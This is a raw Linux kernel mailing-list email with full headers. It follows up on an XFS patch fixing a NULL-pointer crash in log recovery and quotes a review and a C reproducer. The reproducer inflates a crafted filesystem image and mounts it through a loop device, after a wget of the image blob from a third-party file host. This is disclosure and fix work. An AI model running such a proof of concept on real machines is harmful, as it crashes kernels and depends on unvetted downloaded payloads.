Authentication-Results: smtp.subspace.kernel.org; arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.210.176
ARC-Seal: i=2; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=pass;
	t=1798418603;
	b=m7Ttj42mJUgySEir1tuw+0JJnjdLIwbeaXTPepxN9pdzoHBz2b0dUtdlLVoDNy+TNZbw
	 ai8TaMNMj7KdqNmYCO43T8EM5P4/BV4mqNcV8q3kLVh9fL4pCOabh5FWtF/NGQlsJW7Ky
	 IugSk1/WJM6BRBjfaelCGUUD00fXhYlydvkoPMzxXCtmOsHSjylHbbgCSjacwXUXPTFgJ
	 6xIvD4gTk4vv0N+lgXbiT82o2QOOrJ+ZWtuxoNEt66E4lvwv6JFI6YIxDDP1Z1Lxvw7Wp
	 iM2/9Ta7Lu95LIVDJ0JlN96CeG8dwxWXiBjBBdh4xULmUwZMlwVxyXcPBHCYqmSlm1Q==
ARC-Message-Signature: i=2; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1798418603;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Forwarded-Encrypted:X-Gm-Message-State:X-Gm-Gg:X-Received:
	 MIME-Version:References:In-Reply-To:From:Date:X-Gm-Features:
	 Message-ID:Subject:To:Cc:Content-Type:Content-Transfer-Encoding;
	bh=HJ2uh2fMWWcvZAfTW892RGLJIYeui9zM0bQ2sCNfyGk=;
	b=Muphoh321nc9N+Mj2Y/KdXpcm9kNbiteCkjpau8gabV/n5Gw+PJZpTI0OgeifG+S1zK/
	 R3iD1wG6/59asusdTLVoeR73lWFjJUaxcLaQlvkP3Tt+uABPK9bXSFmNZWi6eUUlBfnEA
	 r7795ULANxoqsm7hXuAcuV5OKwc+3CPhzGHpC5SkJm0vCrew4OvQqxWGorBGPTb74ZQT8
	 nK4Qr76doN/GT88xJS4m6uuoZz61YgOparMO27Y8FtF76nhObEVEO2yAeaNaf2abeUpIZ
	 aVYPvUF9Ll7CIpsVP/X9USLE1DCX3aXsLLX1AHdzW9XRkgn6qMmHdxJ8q1aaZt2Vp+A==
ARC-Authentication-Results: i=2; smtp.subspace.kernel.org; 
	dmarc=pass header.from=asu.edu;
	spf=pass smtp.mailfrom=asu.edu;
	dkim=pass header.d=asu.edu header.i=@asu.edu header.a=rsa-sha256 header.s=google header.b=QFZidaHz;
	arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.210.176
Received: from mail-pf1-f176.google.com (mail-pf1-f176.google.com [209.85.210.176])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 13EDB606A32A
	for <linux-xfs@vger.kernel.org>; Mon, 28 Dec 2026 00:43:22 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 13EDB606A32A
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=none dis=none) header.from=asu.edu
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=asu.edu
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key, unprotected) header.d=asu.edu header.i=@asu.edu header.a=rsa-sha256 header.s=google header.b=QFZidaHz
Received: by mail-pf1-f176.google.com with SMTP id d2e1a72fcca58-8f24950ad78so1941587b3a.0
        for <linux-xfs@vger.kernel.org>; Sun, 27 Dec 2026 16:43:22 -0800 (PST)
ARC-Seal: i=1; a=rsa-sha256; t=1798418602; cv=none;
        d=google.com; s=arc-20260327;
        b=k5K8POHbuPQimZ8akw4sSScVDl4J4MCeQghzVkQPXX1cCfLy/UFgextrxIIxpKG3pi
         a5ooGEmke+4MosnpSV49sii5Fhq65WxHV9WNUD87yZ+sUs3MxUuZGiNZO4n1WiFG9k3+
         S21VHT3rhgQviuKuujp63z3OhxgZdUc4OV0VpTPVydvXOyYAzVGuAHsJBaHqoEgZcAJx
         J7RsYo0mvsRamk+sph7/3rIIP5aECGeNiP7HudRew5kzNDyWp6uBpfF2SminN5N60eFj
         +tUXj6JQjKhtUigzara2fUPHvUgzhDPIH3QO23TqWDSvNfbVBGMwMsUzUhIE/ooAIxWR
         0AIQ==
ARC-Message-Signature: i=1; a=rsa-sha256; c=relaxed/relaxed; d=google.com; s=arc-20260327;
        h=content-transfer-encoding:cc:to:subject:message-id:date:from
         :in-reply-to:references:mime-version:dkim-signature;
        bh=HJ2uh2fMWWcvZAfTW892RGLJIYeui9zM0bQ2sCNfyGk=;
        fh=BXV2aCx7eAF6NJv1Rx4oxt7oCpOw5JgPeAWNCPPlQnU=;
        b=jeXAONRPHJhqDajcpk6E/F+cVGzHRXaXJdFTT3hih3uj8Pcp1zOnBuokn0nBUyCsiS
         pmVuQpDL6oxL6Uv0pgCPo1PlUFtPaqPuXRiNyOeP448e7eFlzz/+YGsqKHEd1pbFGrk/
         ZNDT6BnlrsrUIlSKLJnxWPNLOXHa9bGc4DBhyB01uFc6IOOM3GKvqNWUPciiHJ89EHqD
         BfAtkQFmCThMImsSk0MCfHd6drsaf8k8S3Lxs8XHTah5ejKzPCXfnni7yjvIDeI7z+hf
         P6lGJXzjxZYEflPKVOzECUorJHyzabz/12XVMvMdRtORTnANc9arFwG9Yro5YumAa2zM
         kyHQ==;
        darn=vger.kernel.org
ARC-Authentication-Results: i=1; mx.google.com; arc=none
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=asu.edu; s=google; t=1798418602; x=1799023402; darn=vger.kernel.org;
        h=content-transfer-encoding:content-type:cc:to:subject:message-id
         :date:from:in-reply-to:references:mime-version:from:to:cc:subject
         :date:message-id:reply-to:content-type;
        bh=HJ2uh2fMWWcvZAfTW892RGLJIYeui9zM0bQ2sCNfyGk=;
        b=QFZidaHzeU/tDsLL3kxRlrYDMIHpmvaoASpBj0F3eDAbAsbQ6Fp4Tx8T14B4wAA+2c
         awKjOZkk7XXjP3t6q79jAFaCc2bxL1+yi6Ah7JSQyQHAASkopGOBV2r04u0b/Gwx+ZR5
         2zVdyl1hqap5PhQg0d3IOUkKy+I63isiwUuFWmHbrhXdjhwZ8mdxuduxCMaqmNZNez/9
         ZfuPwzGUlpbz1VTYHmumOIBZFmFHyrom+TqAaxTvqjq5U3J7AwXCsNUY2V1RcZDCoA0g
         ryv1Z+cgGnJvIy6afb6hctakaCYvfqesf+lc1zXB/WjZe6KvTx4B0rcEFmcSBGWqH/xP
         Q/Uw==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1798418602; x=1799023402;
        h=content-transfer-encoding:content-type:cc:to:subject:message-id
         :date:from:in-reply-to:references:mime-version:x-gm-gg
         :x-gm-message-state:from:to:cc:subject:date:message-id:reply-to
         :content-type;
        bh=HJ2uh2fMWWcvZAfTW892RGLJIYeui9zM0bQ2sCNfyGk=;
        b=FC+a93bHijpjPh6i41pelxbi+mmDhM1tJtsbCTQYHuGqrl6r0AFjkR5ULS3aGiY8Kp
         dIyim8lLeLv9Q5rYaDImJKTh+VNFO1HaR2XsXESODrf+BIW9xKq21+VcPuFVW/gkj3ty
         EO8ANOeZr1RedrrbrYAkvAq4yqvQvd9/SqLDa7FQVrxL4lWehsE8uia/HoLZyi3Te4b1
         Xu5+mI+CmASKiXHqu2GnwtQs6zclpe5pp3pu9KnqkblBQOKKPuz7tESF/LNunHhcqJ6c
         8nC3zNsFoGvOSJ+wlxTzv+4wyPKEFDo/VT0hPooD02iB+qu++exlxR1lpeOLk3rQuGlx
         hixw==
X-Forwarded-Encrypted: i=1; AL+hErFX7dRfEMxdRTMHYNNg2hJ+amaTsaY2jcfQe8oik1BgrmyVNQ6ZKTQFu5iEjG9JRgAl+xzciUjFD1w=@vger.kernel.org
X-Gm-Message-State: AB4q+uEwzSEK9vuSCRcvXqQbsQHrB93yFZxMhLq0xY0V+d9pdqs70tbC
	AEuTN7OO3kpLuoet5tNV8OeLFOwgVVGcAYjv2yYoa9SMrT2VVbvrm7D0bekD/Ml1RCPDAQezk/q
	dykWI94fHp22yCPkbfv5CohQ6bp6J4icbuKfSD+8c
X-Gm-Gg: AZFdTZffyo0YlyLXVhWuchGa+8UlwSiz9nGLtTFx8EMhvzuc6NLUZjVK6hj99EQMgbq
	pT1stCGXG/P81xYDHxdr+yyl4Pf399xNBjWbs+WnZhUsrRngFmAJ6DKrY3iEmUYIRD3/iYBbnvc
	rg39DSsc8HoqPMYqEVt2+Kn9jk8W6KjAwJv6R74upCBSTgXygRt/uIBeMwZA8Rgde/9qIoQwvam
	JutBL95qXHkHxscLRBv5kiaTgOmCXaKeo3Rgas2HCesodKaLIpvF0Avrd2N25pE/6fV8ZB4K70o
	+jcU9ZNI1/pOnLovTrXe5QwlWWpPNn3AIM4GMHprO9klOmhvcMhnOUd7gUpE0wjNWPydOB1O9OO
	7QcDjHUS+4rsJBZQ1RcU05iYQ6MrizUWbeN1GdeVvbwapU5CM709HLJB2hyfjjiY1pn5XTfd3pq
	u+JybyzZtQR/PTxyKP1Xj9McrkxNgNONAS9A==
X-Received: by 2002:a17:90b:560d:b0:3bc:c13:ebce with SMTP id
 98e67ed59e1d1-3bc0c13ed26mr9731021a91.57.1798418602262; Sun, 27 Dec 2026
 16:43:22 -0800 (PST)
X-Mailing-List: linux-xfs@vger.kernel.org
List-Id: <linux-xfs.vger.kernel.org>
List-Post: <mailto:linux-xfs@vger.kernel.org>
List-Help: <mailto:linux-xfs+help@vger.kernel.org>
List-Subscribe: <mailto:linux-xfs+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:linux-xfs+unsubscribe@vger.kernel.org>
List-Owner: <mailto:linux-xfs+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
References: <20260712220854.3131445-1-xmei5@asu.edu> <alSr3bJ8yow3ID9K@infradead.org>
 <CAPpSM+QN-6pgBYLfyYVmBr1b1gXsuOgTci-4V8qwd4wewzf4Mw@mail.gmail.com>
In-Reply-To: <CAPpSM+QN-6pgBYLfyYVmBr1b1gXsuOgTci-4V8qwd4wewzf4Mw@mail.gmail.com>
From: Xiang Mei <xmei5@asu.edu>
Date: Sun, 27 Dec 2026 17:43:11 -0700
X-Gm-Features: Aa3M54oZjKJ53mCS99pfqF7HKAXGUmIL3fKLucu1ZAHMFuCuE-5stIRkhhyfNSY
Message-ID: <CAPpSM+RhYHhzpjMb2C2wUAdDRrz7GhZgyj2=gET_y5Txd_fLFg@mail.gmail.com>
Subject: Re: [PATCH] xfs: reject log continuation for a header-only item in recovery
To: Christoph Hellwig <hch@infradead.org>
Cc: Carlos Maiolino <cem@kernel.org>, linux-xfs@vger.kernel.org, linux-kernel@vger.kernel.org, 
	bestswngs@gmail.com
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: quoted-printable

On Tue, Jul 14, 2026 at 6:02=E2=80=AFPM Xiang Mei <xmei5@asu.edu> wrote:
>
> On Mon, Jul 13, 2026 at 2:12=E2=80=AFAM Christoph Hellwig <hch@infradead.=
org> wrote:
> >
> > On Sun, Jul 12, 2026 at 03:08:54PM -0700, Xiang Mei wrote:
> > > On an XLOG_WAS_CONT_TRANS op, xlog_recover_add_to_cont_trans() extend=
s the
> > > tail item's last region via item->ri_buf[item->ri_cnt-1] without chec=
king
> > > that the item has one. A header-only item, created by
> > > xlog_recover_add_to_trans() when a transaction's first op is a bare
> > > sizeof(struct xfs_trans_header) op carrying XFS_TRANS_HEADER_MAGIC, s=
its on
> > > r_itemq with ri_cnt =3D=3D 0 and ri_buf =3D=3D NULL. A crafted log wh=
ose ops are
> > > XLOG_START_TRANS, that header op, then XLOG_WAS_CONT_TRANS thus
> > > dereferences ((struct kvec *)NULL)[-1] and faults during mount(2) log
> > > recovery of an untrusted XFS image.
> > >
> > > A valid XLOG_WAS_CONT_TRANS only follows a region written with
> > > XLOG_CONTINUE_TRANS, so ri_cnt >=3D 1 always holds for a real log. Re=
ject the
> > > ri_cnt =3D=3D 0 case as corruption with -EFSCORRUPTED, which the call=
er already
> > > propagates to abort recovery.
> >
> > Looks good:
> >
> > Reviewed-by: Christoph Hellwig <hch@lst.de>
> >
> > Can you share your code to generate these malformed logs?  Because it
> > would be really useful  to test these conditions regularly in xfstests.=
.
> >
>
> Of course. Here is some information to reproduce the bug:
>
> 1. CONFIGS:
> ```
> CONFIG_XFS_FS=3Dy
> CONFIG_BLK_DEV_LOOP=3Dy
> CONFIG_BLK_DEV_LOOP_MIN_COUNT=3D0
> CONFIG_TMPFS=3Dy
> CONFIG_KASAN=3Dy
> CONFIG_KASAN_INLINE=3Dy
> ```
>
> 2. Reproducer (gcc ./exp.c -o ./exploit -lpthread -static -lz -w)
> ```c
> #define _GNU_SOURCE
> #include <stdio.h>
> #include <stdlib.h>
> #include <string.h>
> #include <fcntl.h>
> #include <unistd.h>
> #include <errno.h>
> #include <sys/ioctl.h>
> #include <sys/mount.h>
> #include <sys/stat.h>
> #include <sys/types.h>
> #include <sys/sysmacros.h>
> #include <linux/loop.h>
> #include <zlib.h>
>
> #include "img_blob.h"
>
> #define IMG_PATH  "/tmp/poc.img"
> #define MNT_PATH  "/tmp/mnt"
>
> static void die(const char *m) { perror(m); exit(1); }
>
> static void inflate_image(void)
> {
>     unsigned char *out =3D malloc(IMG_ORIG_SIZE);
>     if (!out) die("malloc");
>
>     z_stream zs;
>     memset(&zs, 0, sizeof(zs));
>     zs.next_in =3D (unsigned char *)img_gz;
>     zs.avail_in =3D img_gz_len;
>     zs.next_out =3D out;
>     zs.avail_out =3D IMG_ORIG_SIZE;
>
>     if (inflateInit2(&zs, 15 + 16) !=3D Z_OK) die("inflateInit2");
>     if (inflate(&zs, Z_FINISH) !=3D Z_STREAM_END) die("inflate");
>     inflateEnd(&zs);
>
>     int fd =3D open(IMG_PATH, O_RDWR | O_CREAT | O_TRUNC, 0644);
>     if (fd < 0) die("open img");
>     if (write(fd, out, zs.total_out) !=3D (ssize_t)zs.total_out) die("wri=
te img");
>     close(fd);
>     free(out);
> }
>
> int main(void)
> {
>     char loopdev[64];
>
>     inflate_image();
>     mkdir(MNT_PATH, 0755);
>
>     int ctl =3D open("/dev/loop-control", O_RDWR);
>     int devnr =3D ioctl(ctl, LOOP_CTL_GET_FREE);
>     close(ctl);
>     snprintf(loopdev, sizeof(loopdev), "/dev/loop%d", devnr);
>
>     int filefd =3D open(IMG_PATH, O_RDWR);
>     if (filefd < 0) die("open img for loop");
>
>     int loopfd =3D open(loopdev, O_RDWR);
>     if (loopfd < 0) die("open loopdev");
>     if (ioctl(loopfd, LOOP_SET_FD, filefd) < 0) die("LOOP_SET_FD");
>     close(filefd);
>
>     mount(loopdev, MNT_PATH, "xfs", 0, "");
>
>     umount(MNT_PATH);
>     ioctl(loopfd, LOOP_CLR_FD, 0);
>     close(loopfd);
>     return 0;
> }
>
> ```
>
> Please compile after `wget https://filebin.net/68g43o706i6a5qw5/img_blob.=
h`
> Please tell me if you need more information to reproduce the bug.
>
> Xiang

Hi XFS maintainers,

Just a gentle follow-up on this patch. I confirmed that the crash is
still reproducible on the latest XFS upstream, even after Weiming's
patch landed:
2094dab19d45 ("xfs: fail recovery on a committed log item with no regions")
As mentioned earlier, the two patches address different recovery paths
and are complementary.

Thanks for your time and review! I'd be happy to address them and send
a revised version if needed.

Xiang
